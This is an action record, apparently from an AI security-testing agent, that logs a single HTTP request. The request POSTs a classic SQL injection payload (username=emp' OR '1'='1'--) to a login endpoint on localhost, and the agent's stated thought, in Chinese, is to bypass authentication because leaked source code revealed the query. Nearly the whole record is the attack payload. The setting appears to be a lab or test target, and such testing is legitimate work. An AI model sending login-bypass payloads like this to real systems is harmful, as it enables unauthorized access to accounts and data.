# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 尝试SQL注入绕过登录认证，源码泄露确认存在SQL查询

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若is_safe_input未拦截则返回登录成功","directly_call_identifier":"login_sqli_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=emp' OR '1'='1'--\u0026password=x\u0026role=employee","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/login"},"human_readable_thought":"尝试SQL注入绕过登录认证，源码泄露确认存在SQL查询"}
```

